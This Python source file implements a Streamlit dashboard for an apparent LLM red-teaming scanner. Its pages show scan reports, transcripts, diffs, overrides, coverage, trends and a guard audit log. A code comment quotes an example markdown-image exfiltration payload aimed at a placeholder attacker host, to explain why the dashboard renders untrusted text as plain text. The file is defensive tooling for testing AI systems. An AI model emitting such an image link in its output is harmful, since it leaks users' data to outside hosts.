"""Streamlit dashboard: scan history, detail with transcripts, diff, overrides, coverage, trends, guard log.

Local only: start it with ``promptheus dashboard`` (binds 127.0.0.1, Streamlit usage stats off).
It reads report files, overrides.jsonl and the guard audit log from disk; the "Run scan" page
is the original quick scan form.
"""

from __future__ import annotations

import json
import os
from pathlib import Path

import pandas as pd
import streamlit as st

from promptheus.dashboard import data as dd

PAGES = ("History", "Scan detail", "Diff", "Overrides", "Coverage", "Trends", "Guard log", "Run scan")


def _reports(dirs_value: str) -> list[dd.ReportInfo]:
    return dd.discover_reports(dd.report_dirs(dirs_value or None))


def _pick(infos: list[dd.ReportInfo], label: str, key: str, index: int = 0) -> dd.ReportInfo | None:
    if not infos:
        st.info("No scan reports found. Write one with `promptheus scan ... --report-file reports/r.json` "
                "and add its folder in the sidebar.")
        return None
    names = [f"{i.modified}  {i.target or '-'}  grade {i.grade or '-'}  ({i.path})" for i in infos]
    choice = st.selectbox(label, range(len(infos)), format_func=lambda n: names[n], index=min(index, len(infos) - 1),
                          key=key)
    return infos[int(choice)]


def page_history(infos: list[dd.ReportInfo]) -> None:
    st.subheader("Scan history")
    if not infos:
        _pick(infos, "", "history-none")
        return
    st.dataframe(pd.DataFrame([i.to_row() for i in infos]), use_container_width=True, hide_index=True)


def page_detail(infos: list[dd.ReportInfo]) -> None:
    st.subheader("Scan detail")
    info = _pick(infos, "Report", "detail-report")
    if info is None:
        return
    report = dd.read_report(Path(info.path)) or {}
    summary = report.get("summary") or {}
    cols = st.columns(4)
    cols[0].metric("Grade", summary.get("grade") or "-")
    cols[1].metric("Risk score", summary.get("risk_score") if summary.get("risk_score") is not None else "-")
    cols[2].metric("Vulnerable", summary.get("vulnerable", 0))
    cols[3].metric("Errors", summary.get("errors", 0))
    for key in ("attack", "audit"):
        if report.get(key):
            with st.expander(f"{key} block"):
                st.json(report[key])
    rows = dd.result_rows(report)
    st.dataframe(pd.DataFrame(rows), use_container_width=True, hide_index=True)
    ids = [str(r["payload_id"]) for r in rows]
    if not ids:
        return
    pid = st.selectbox("Result", ids, key="detail-result")
    row = next(r for r in report["results"] if str(r.get("payload_id")) == pid)
    # Report text is untrusted (target replies, judge reasoning quoting them): plain text only, so a
    # markdown image such as ![](https://attacker/?d=...) is never fetched by the reviewer's browser.
    st.text(f"{row.get('name')} | {dd.result_state(row)} | {row.get('severity')} | {row.get('category')}")
    for msg in dd.transcript(row):
        with st.chat_message("user" if msg["role"] == "user" else "assistant"):
            st.text(str(msg["content"]))
    if row.get("reasoning"):
        st.markdown("**Verdict reasoning:**")
        st.text(str(row["reasoning"]))
    if row.get("attack"):
        with st.expander("Adaptive attack log"):
            st.json(row["attack"])


def page_diff(infos: list[dd.ReportInfo]) -> None:
    st.subheader("Diff two scans")
    if len(infos) < 2:
        st.info("Need at least two reports.")
        return
    old = _pick(infos, "Old report", "diff-old", index=1)
    new = _pick(infos, "New report", "diff-new", index=0)
    if old is None or new is None:
        return
    try:
        result = dd.diff_paths(Path(old.path), Path(new.path))
    except dd.ReportFormatError as e:
        st.error(str(e))
        return
    st.write(result["counts"])
    for bucket in ("new_vulnerable", "still_vulnerable", "fixed", "new_safe", "skipped_or_error"):
        if result.get(bucket):
            st.markdown(f"**{bucket}**")
            st.dataframe(pd.DataFrame(result[bucket]), use_container_width=True, hide_index=True)


def page_overrides(infos: list[dd.ReportInfo], overrides_path: str) -> None:
    st.subheader("Overrides")
    path = Path(overrides_path)
    rows, error = dd.override_rows(path)
    if error:
        st.error(error)
    st.caption(f"{path} (append-only; the latest record per target and payload wins)")
    st.dataframe(pd.DataFrame(rows), use_container_width=True, hide_index=True)
    info = _pick(infos, "Report to correct", "ov-report")
    if info is None:
        return
    report = dd.read_report(Path(info.path)) or {}
    ids = [str(r.get("payload_id")) for r in report.get("results") or []]
    with st.form("override-form"):
        pid = st.selectbox("Payload", ids)
        verdict = st.radio("Verdict", ("vulnerable", "safe"), horizontal=True)
        severity = st.selectbox("Severity (vulnerable only)", ("High", "Critical", "Medium", "Low"))
        reason = st.text_input("Reason", key="ov-reason")
        submitted = st.form_submit_button("Record override")
    if submitted:
        try:
            ov = dd.add_override(Path(info.path), payload_id=pid, verdict=verdict,
                                 severity=severity if verdict == "vulnerable" else None, reason=reason,
                                 overrides_path=path)
        except dd.OverridesError as e:
            st.error(str(e))
        else:
            st.success(f"Recorded {ov.payload_id} -> {ov.verdict}; report rescored.")


def page_coverage(infos: list[dd.ReportInfo]) -> None:
    st.subheader("Coverage")
    info = _pick(infos, "Report (optional)", "cov-report") if infos else None
    cov = dd.coverage_for(dd.read_report(Path(info.path)) if info else None)
    st.dataframe(pd.DataFrame(dd.coverage_summary(cov)), use_container_width=True, hide_index=True)
    for name, section in (cov.get("taxonomies") or {}).items():
        st.markdown(f"**{section.get('title') or name}**")
        st.dataframe(pd.DataFrame(section.get("ids") or []), use_container_width=True, hide_index=True)


def page_trends(infos: list[dd.ReportInfo]) -> None:
    st.subheader("Risk score and grade trends")
    targets = sorted({i.target for i in infos if i.target})
    target = st.selectbox("Target", ["(all)", *targets], key="trend-target")
    points = dd.trends(infos, None if target == "(all)" else target)
    if not points:
        st.info("No reports.")
        return
    frame = pd.DataFrame(points).set_index("modified")
    st.line_chart(frame[["risk_score"]])
    st.line_chart(frame[["grade_value", "vulnerable"]])
    st.caption("grade_value: A=4, B=3, C=2, D=1, empty when the scan was incomplete or inconclusive")
    st.dataframe(pd.DataFrame(points), use_container_width=True, hide_index=True)


def page_guard(log_path: str) -> None:
    from promptheus.guard.server import read_audit_log

    st.subheader("Guard audit log")
    entries = read_audit_log(Path(log_path))
    st.caption(f"{log_path}: {len(entries)} request(s); times are UTC")
    if not entries:
        return
    summary = dd.guard_summary(entries)
    cols = st.columns(3)
    cols[0].metric("Requests", summary["requests"])
    cols[1].metric("Blocked", summary["decisions"].get("block", 0))
    cols[2].metric("Would block (monitor)", summary["would_block_in_monitor"])
    st.bar_chart(pd.DataFrame(summary["by_day"]).T.fillna(0))
    st.dataframe(pd.DataFrame(summary["top_rules"], columns=["rule", "hits"]), use_container_width=True, hide_index=True)
    st.dataframe(pd.DataFrame([{**e, "findings": json.dumps(e.get("findings"))} for e in entries[-500:]]),
                 use_container_width=True, hide_index=True)


def page_run() -> None:
    from promptheus.adapters.rest import RestAPITarget
    from promptheus.core.engine import RedTeamEngine
    from promptheus.core.judge.evaluator import JudgeConfigError

    st.subheader("Run a quick scan")
    target_url = st.text_input("Target URL", placeholder="https://your-api.com/chat")
    if st.button("Start Attack"):
        if not target_url:
            st.error("Please enter a Target URL.")
            return
        with st.spinner("Running scan..."):
            engine = RedTeamEngine(RestAPITarget(target_url))
            try:
                report = engine.run_scan(verbose_console=False)
            except JudgeConfigError as e:  # wrong judge model, base URL or key
                st.error(f"Scan stopped: {e}")
                return
        rows = [{"Payload": r.name, "Verdict": r.verdict, "Severity": r.severity, "Reasoning": r.reasoning}
                for r in report.results]
        for warning in report.warnings():
            st.warning(warning)

        def highlight(row):
            if row["Verdict"] == "Vulnerable":
                return ["background-color: #ffcccc"] * len(row)
            if row["Verdict"] in ("Error", "Mock"):
                return ["background-color: #fff3cd"] * len(row)
            return [""] * len(row)

        st.dataframe(pd.DataFrame(rows).style.apply(highlight, axis=1), use_container_width=True)


def run() -> None:
    st.set_page_config(page_title="PROMPTHEUS", layout="wide")
    st.title("PROMPTHEUS")
    with st.sidebar:
        page = st.radio("Page", PAGES, key="page")
        dirs = st.text_input("Report folders", value=os.pathsep.join(str(p) for p in dd.report_dirs()),
                             help="Folders (os.pathsep separated) searched for scan reports, depth 3")
        overrides_path = st.text_input("Overrides file", value="overrides.jsonl")
        guard_log = st.text_input("Guard audit log", value="guard-audit.jsonl")
    infos = _reports(dirs) if page not in ("Guard log", "Run scan") else []
    if page == "History":
        page_history(infos)
    elif page == "Scan detail":
        page_detail(infos)
    elif page == "Diff":
        page_diff(infos)
    elif page == "Overrides":
        page_overrides(infos, overrides_path)
    elif page == "Coverage":
        page_coverage(infos)
    elif page == "Trends":
        page_trends(infos)
    elif page == "Guard log":
        page_guard(guard_log)
    else:
        page_run()


if __name__ == "__main__":
    run()
